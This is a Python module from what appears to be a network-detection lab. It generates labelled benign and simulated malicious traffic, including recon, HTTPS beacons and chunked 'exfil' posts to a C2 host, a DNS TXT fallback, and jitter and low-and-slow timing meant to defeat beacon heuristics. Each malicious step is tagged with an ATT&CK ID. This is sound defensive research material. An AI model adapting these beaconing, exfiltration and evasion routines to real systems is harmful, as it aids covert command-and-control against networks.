"""Shared network behaviors for lab roles. Benign and malicious primitives live
together and use the same client (common.net), so only behavior differs across
classes. Only malicious actions are written to the run-log (ground truth); benign
actions are not, so a window is labelled by the malicious flows it contains.

To keep labelling unambiguous on a single host, a host's benign and malicious
traffic must go to DISJOINT destinations: benign -> target_env, malicious -> C2.
Then the source-aware 5-tuple+time join never confuses them.
"""
from __future__ import annotations

import base64

from common import net
from roles import runlog

BENIGN_ENDPOINTS = ("/api/health", "/api/data", "/api/update", "/", "/assets/7")


def parse_dests(s: str) -> list[tuple[str, str]]:
    """Parse 'target_env:8000,ext1:443,ext2:443' into [(name, port), ...]."""
    out = []
    for d in s.split(","):
        d = d.strip()
        if not d:
            continue
        name, _, port = d.partition(":")
        out.append((name, port or "443"))
    return out


# ---- benign (unlogged) ----
def benign_poll(dests: list[tuple[str, str]], rng) -> None:
    """One benign request to a randomly chosen legitimate destination. Spreading benign
    traffic across several destinations removes the 'new destination == malicious' signal
    so the C2 is just one more IP among many."""
    name, port = rng.choice(dests)
    ep = rng.choice(BENIGN_ENDPOINTS)
    try:
        net.http_get(f"https://{name}:{port}{ep}")
    except Exception:
        pass


def benign_dns(dns_ip: str, rng) -> None:
    try:
        net.dns_query(f"svc{rng.randint(1, 8)}.corp.internal", dns_ip)
    except Exception:
        pass


# ---- malicious (logged to run-log as ground truth) ----
def recon(target_name: str, target_ip: str, self_ip: str) -> None:
    for ep in BENIGN_ENDPOINTS:
        try:
            net.http_get(f"https://{target_name}:8000{ep}")
        except Exception:
            pass
        runlog.log(src_ip=self_ip, dst_ip=target_ip, dst_port=8000, proto="tcp",
                   state="RECON", mitre="T1595")


def beacon(c2_name: str, c2_ip: str, self_ip: str) -> bool:
    blocked = False
    try:
        r = net.http_post(f"https://{c2_name}:8443/telemetry", data=b"ping")
        blocked = r.status_code == 403
    except Exception:
        blocked = True
    runlog.log(src_ip=self_ip, dst_ip=c2_ip, dst_port=8443, proto="tcp",
               state="BEACON", mitre="T1071.001")
    return blocked


def dns_fallback(c2_ip: str, self_ip: str, rng) -> None:
    try:
        net.dns_query(f"{rng.randint(1000, 9999)}.stage1.cdn-routing.net", c2_ip, qtype="TXT")
    except Exception:
        pass
    runlog.log(src_ip=self_ip, dst_ip=c2_ip, dst_port=53, proto="udp",
               state="DNS_FALLBACK", mitre="T1071.004")


def exfil(c2_name: str, c2_ip: str, self_ip: str, rng) -> None:
    blob = base64.b64encode(bytes(rng.randrange(256) for _ in range(rng.randint(400, 1600))))
    for i in range(0, len(blob), 512):
        try:
            net.http_post(f"https://{c2_name}:8443/telemetry", data=blob[i:i + 512])
        except Exception:
            pass
        runlog.log(src_ip=self_ip, dst_ip=c2_ip, dst_port=8443, proto="tcp",
                   state="EXFIL", mitre="T1041")
        net.jittered_sleep(1, 0.3)


def beacon_interval(evasion: str, rng) -> tuple[float, float]:
    """(base_seconds, jitter_fraction) for the beacon cadence, per evasion mode."""
    if evasion == "jitter":
        return 15.0, 0.5            # wide jitter: defeats low-iat_cv beacon heuristic
    if evasion == "slow":
        return rng.uniform(60, 120), 0.4   # low-and-slow: <=1 beacon per 60s window
    return 15.0, rng.uniform(0.20, 0.35)   # baseline
